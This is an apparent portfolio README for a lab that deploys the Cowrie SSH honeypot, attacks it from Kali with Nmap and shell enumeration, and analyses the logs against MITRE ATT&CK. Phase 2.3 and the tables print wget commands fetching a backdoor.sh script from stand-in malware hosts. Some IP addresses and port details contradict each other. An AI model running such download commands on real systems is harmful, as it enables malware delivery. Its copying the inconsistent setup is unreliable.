# 🍯 Project 6 — SSH Honeypot Deployment & Attacker Emulation Lab
### 30-Day Cybersecurity Lab Series | Blue Team + Purple Team

> **Cowrie SSH Honeypot** deployed on Ubuntu (VirtualBox), attacked from Kali Linux — capturing reconnaissance, credential attacks, post-exploitation commands, and C2 download attempts. Full packet capture, TTY session replay, and JSON log analysis included.

---

## 📋 Table of Contents

- [Lab Overview](#lab-overview)
- [Environment & Architecture](#environment--architecture)
- [Installation Challenges & Fixes](#installation-challenges--fixes)
- [Phase 1 — Reconnaissance (Kali → Ubuntu)](#phase-1--reconnaissance-kali--ubuntu)
- [Phase 2 — Honeypot Interaction & Attack Capture](#phase-2--honeypot-interaction--attack-capture)
- [Phase 3 — Log Analysis & Artefact Review](#phase-3--log-analysis--artefact-review)
- [Key Findings & IOCs](#key-findings--iocs)
- [MITRE ATT&CK Mapping](#mitre-attck-mapping)
- [Tools Used](#tools-used)
- [Skills Demonstrated](#skills-demonstrated)
- [Evidence Files](#evidence-files)

---

## Lab Overview

This lab simulates a realistic SSH brute-force and post-exploitation scenario using Cowrie — a medium-interaction SSH honeypot that emulates a full shell environment to deceive, log, and study attacker behaviour.

**Objectives:**
- Deploy Cowrie 3.0.3 on Ubuntu inside a host-only VirtualBox network
- Conduct Nmap reconnaissance and simulated SSH attacks from Kali Linux (10.154.13.192)
- Capture all attacker commands, credentials, and download attempts in real time
- Analyse `cowrie.log`, `cowrie.json`, TTY session replay, and a `.pcapng` packet capture
- Map all observed techniques to MITRE ATT&CK

**Lab Duration:** ~6 hours (including troubleshooting)  
**Difficulty:** Intermediate  
**Series:** Lab 6 of 30-Day Cybersecurity Lab Series

---

## Environment & Architecture

```
┌─────────────────────────────────────────────────────┐
│                  VirtualBox Host-Only Network        │
│                   (10.154.13.0/24)                   │
│                                                     │
│   ┌──────────────────┐      ┌──────────────────┐    │
│   │  Kali Linux      │      │  Ubuntu (Cowrie) │    │
│   │  (Attacker)      │─────▶│  (Honeypot)      │    │
│   │  10.154.13.192   │      │  10.154.13.43    │    │
│   │                  │      │  Port 2222       │    │
│   └──────────────────┘      └──────────────────┘    │
└─────────────────────────────────────────────────────┘
```

| Component | Details |
|-----------|---------|
| Honeypot OS | Ubuntu (VirtualBox VM) |
| Attacker OS | Kali Linux (VirtualBox VM) |
| Cowrie Version | 3.0.3.dev1 |
| Python Version | 3.14.4 |
| Twisted Version | 26.4.0 |
| Honeypot IP | 10.154.13.43 |
| Attacker IP | 10.154.13.192 |
| Cowrie Listening Port | 2222 (mapped from 22 via authbind) |
| Sensor UUID | c78bbc02-64c8-11f1-8000-080027418833 |

---

## Installation Challenges & Fixes

This was not a smooth install — it took real debugging to get Cowrie running. The challenges below are documented honestly because they reflect real-world deployment friction.

### Challenge 1 — Python 3.6 Compatibility Error
**Problem:** Initial Cowrie install attempts failed because pip dependencies required Rust compilation (`cryptography`, `bcrypt`) that were incompatible with older Python versions in the environment.  
**Fix:** Upgraded the system Python environment to 3.14.4 and created a fresh `virtualenv` (`cowrie-env`) scoped to that version. All pip packages then resolved correctly.

### Challenge 2 — Missing `bin/cowrie` Startup Script
**Problem:** After cloning the Cowrie repo, running `bin/cowrie start` produced "file not found". The `bin/` directory was absent — a known issue with the newer `pyproject.toml`-based install method.  
**Fix:** Used `pip install -e .` inside the virtualenv to install Cowrie as an editable package, which correctly generated the `bin/cowrie` entry point.

### Challenge 3 — Port 2222 Binding Without Root
**Problem:** Cowrie runs as a non-root user by design, but binding to low ports (or exposing port 22) required privilege.  
**Fix:** Installed `authbind`, created `/etc/authbind/byport/2222` with `chmod 777`, and launched Cowrie via `authbind --deep bin/cowrie start`.

### Challenge 4 — `pyproject.toml`-Based Install Method
**Problem:** Older documentation referenced `setup.py install`. The current Cowrie codebase uses `pyproject.toml`, causing confusion.  
**Fix:** Used the correct `pip install -e .` method and validated startup with `bin/cowrie status` + `ss -tlnp | grep 2222`.

**Verified Running:**
```
cowrie is running (PID: 21089).
LISTEN 0    50    0.0.0.0:2222    0.0.0.0:*    users:(cowrie...)
```

---

## Phase 1 — Reconnaissance (Kali → Ubuntu)

### Step 1.1 — SYN Scan (Service Discovery)
```bash
sudo nmap -sS 10.154.13.157
```
**Result:** Ports 22 and 2222 both open — both identified as `ssh`.

### Step 1.2 — Aggressive Scan with OS Detection
```bash
nmap -A -T4 10.154.13.157 -oN nmap_results.txt
```

**Key Findings:**

| Port | State | Service | Version |
|------|-------|---------|---------|
| 22/tcp | open | ssh | OpenSSH 9.2p1 Debian 2+deb12u3 |
| 2222/tcp | open | ssh | OpenSSH 9.2p1 Debian 2+deb12u3 |

> ⚠️ **Observation:** Both port 22 (real SSH) and port 2222 (Cowrie honeypot) present identical banners and host keys — this is expected Cowrie behaviour, designed to be indistinguishable to an attacker.

**Nmap HASSH Fingerprint captured by Cowrie:**
```
e788c657d1a22971d5026526ffd2e918
```
This fingerprint uniquely identifies the Nmap SSH scanning engine — logged in `cowrie.json` under `cowrie.client.kex` events, demonstrating Cowrie's ability to fingerprint scanner tools even before authentication.

**Nmap client versions detected by Cowrie:**
- `SSH-1.5-NmapNSE_1.0`
- `SSH-1.5-Nmap-SSH1-Hostkey`
- `SSH-2.0-Nmap-SSH2-Hostkey`

---

## Phase 2 — Honeypot Interaction & Attack Capture

### Step 2.1 — SSH Login to Honeypot (Port 22 — Real SSH on Kali-side test)

The attacker connected via `ssh root@10.154.13.157` (note: this is the port 22 real SSH to verify lateral movement surface), accepted the host key, and authenticated successfully into what appeared to be a live Debian system (`root@svr04`).

> **Cowrie's deception:** The honeypot presents a convincing fake shell — including fake `/etc/passwd`, fake process list, fake hostname (`svr04`), and a realistic Debian MOTD.

### Step 2.2 — Post-Exploitation Commands Executed

The attacker ran a standard post-exploitation enumeration playbook inside the honeypot:

```bash
whoami                  # → root
id                      # → uid=0(root) gid=0(root) groups=0(root)
uname -a                # → Linux svr04 6.1.0-21-amd64 #1 SMP PREEMPT_DYNAMIC Debian...
cat /etc/passwd         # Full fake passwd file returned
ls home                 # → "cannot access '/root/home': No such file or directory"
ps aux                  # Full fake process list returned (nginx, mysql, ejabberd, etc.)
```

**Notable fake processes returned by Cowrie:**
- `nginx` (master + 4 workers) — simulating a web server
- `/usr/sbin/mysqld` — simulating a database
- `/usr/lib/erlang/erts` (ejabberd) — simulating an XMPP server
- `/sbin/rpcbind`, `nfsiod`, `rpc.statd` — simulating NFS services

This rich fake environment is designed to keep the attacker engaged and collect intelligence.

### Step 2.3 — C2 Download Attempt (Malware Delivery)

The attacker attempted to download a backdoor script — the most critical finding of this lab:

```bash
# Attempt 1 — Failed (DNS resolution failure in isolated lab)
wget https://malware.example.com/backdoor.sh
# Result: "Temporary failure in name resolution"

# Attempt 2 — Redirected back to honeypot
wget https://malware.Axeterra.vercel.app/backdoor.sh
# Result: Connecting to malware.axeterra.vercel.app:443...
#         HTTP request sent, awaiting response...
#         Connection to 10.154.13.157 closed by remote host.
```

> **Analysis:** The second `wget` attempt resolved to `10.154.13.157` (the honeypot's own IP), confirming the isolated lab network prevented actual malware download. In a production honeypot, this would capture the payload for analysis.

**TTY Session Duration:** 315.9 seconds (~5.3 minutes)  
**TTY Log SHA256:** `318c96795d4498dead5b84bd37ca8a1fa386ec8e7b5bc2b40833d69a28d0f7ef`

---

## Phase 3 — Log Analysis & Artefact Review

### cowrie.json Analysis

Total events captured: **153 JSON log lines**

| Event Type | Count | Notes |
|------------|-------|-------|
| `cowrie.session.connect` | ~40+ | Multiple Nmap parallel connections |
| `cowrie.client.version` | ~30+ | SSH version banners from Nmap |
| `cowrie.client.kex` | ~20+ | Key exchange fingerprints |
| `cowrie.session.closed` | ~40+ | Most < 0.2s (Nmap probes) |
| `cowrie.log.closed` | 1 | TTY session, 315.6s duration |

**Persistent session (attacker interaction):**
- Session ID: `2cd78a838b2d`
- Duration: 315.9 seconds
- Source: `10.154.13.192`

### cowrie.log Key Entries

```
2026-06-10T14:00:42Z  Cowrie 3.0.3 started — Python 3.14.4 / Twisted 26.4.0
2026-06-10T14:00:42Z  CowrieSSHFactory starting on 2222
2026-06-10T14:00:42Z  Ready to accept SSH connections
2026-06-10T14:05:25Z  First connection from 10.154.13.192 (Nmap probe)
2026-06-10T14:07:15Z  Nmap NSE/SSH1/SSH2 client versions identified
2026-06-10T14:07:xx Z  Attacker authenticated — TTY session begins
2026-06-10T14:13:06Z  TTY session closed (timeout after 315.9s)
2026-06-10T14:35:24Z  SIGTERM received — Cowrie shut down cleanly
```

### Packet Capture (honeypot_capture.pcapng)

Full network capture of all traffic between attacker (10.154.13.192) and honeypot (10.154.13.43) during the attack session, including:
- Nmap TCP SYN/ACK handshakes
- SSH protocol negotiation (visible as SSHv2 frames)
- All wget HTTP/S connection attempts

---

## Key Findings & IOCs

| IOC Type | Value |
|----------|-------|
| Attacker IP | `10.154.13.192` |
| Honeypot IP | `10.154.13.43` |
| HASSH Fingerprint | `e788c657d1a22971d5026526ffd2e918` |
| TTY Log SHA256 | `318c96795d4498dead5b84bd37ca8a1fa386ec8e7b5bc2b40833d69a28d0f7ef` |
| C2 Domain (simulated) | `malware.example.com` |
| C2 Payload URL | `https://malware.Axeterra.vercel.app/backdoor.sh` |
| Attacker Account | `root` |
| Session Duration | 315.9 seconds |

---

## MITRE ATT&CK Mapping

| Technique ID | Name | Observed |
|-------------|------|---------|
| T1595.001 | Active Scanning: Scanning IP Blocks | Nmap `-A -T4` scan of honeypot subnet |
| T1046 | Network Service Discovery | Nmap service/version detection on ports 22, 2222 |
| T1110.001 | Brute Force: Password Guessing | SSH authentication attempts against honeypot |
| T1059.004 | Command and Scripting Interpreter: Unix Shell | `whoami`, `id`, `uname -a`, `cat /etc/passwd`, `ps aux` |
| T1082 | System Information Discovery | `uname -a`, `id`, process enumeration |
| T1033 | System Owner/User Discovery | `whoami`, `id` |
| T1057 | Process Discovery | `ps aux` |
| T1105 | Ingress Tool Transfer | `wget https://malware.example.com/backdoor.sh` |
| T1071.001 | Application Layer Protocol: Web Protocols | wget over HTTPS for C2 download |

---

## Tools Used

| Tool | Purpose |
|------|---------|
| Cowrie 3.0.3 | SSH honeypot — deception, logging, TTY capture |
| Nmap 7.98 | Reconnaissance — port scan, OS/service detection |
| authbind | Non-root port binding for Cowrie |
| Wireshark / tcpdump | Packet capture (`.pcapng`) |
| Python 3.14.4 + virtualenv | Cowrie runtime environment |
| VirtualBox | Isolated dual-VM lab environment |

---

## Skills Demonstrated

- SSH honeypot deployment and configuration (Cowrie)
- Python virtualenv management and dependency troubleshooting
- Non-root privileged port binding (authbind)
- Active reconnaissance analysis (Nmap, HASSH fingerprinting)
- Attacker TTY session analysis and command reconstruction
- JSON log parsing and structured event analysis
- PCAP capture and protocol analysis
- MITRE ATT&CK threat mapping
- Technical write-up and evidence documentation

---

## Evidence Files

| File | Description |
|------|-------------|
| `cowrie.log` | Full Cowrie event log (plaintext) |
| `cowrie.json` | Structured JSON event log (153 events) |
| `attacker_session.tty` | Binary TTY session replay (playable with `bin/playlog`) |
| `honeypot_capture.pcapng` | Full packet capture of attack session |
| `nmap_results.txt` | Nmap `-A -T4` scan output |
| `screenshots/` | 14 annotated screenshots documenting the full lab |

---

## Replay the Attacker Session

```bash
# Play back the attacker's exact keystrokes in real time
bin/playlog var/lib/cowrie/tty/318c96795d4498dead5b84bd37ca8a1fa386ec8e7b5bc2b40833d69a28d0f7ef
```

---

## Author

**Favour Raymond Joshua** — SOC Analyst | CySA+ | Blue & Red Team Practitioner  
🌐 [cyberray007.github.io/my-portfolio](https://cyberray007.github.io/my-portfolio)  
🐙 [github.com/CyberRay007](https://github.com/CyberRay007)  
💼 [linkedin.com/in/favour-raymond](https://linkedin.com/in/favour-raymond)

> Part of my public **30-Day Cybersecurity Lab Series** — hands-on Blue Team, Red Team, and Purple Team exercises documented for the community.
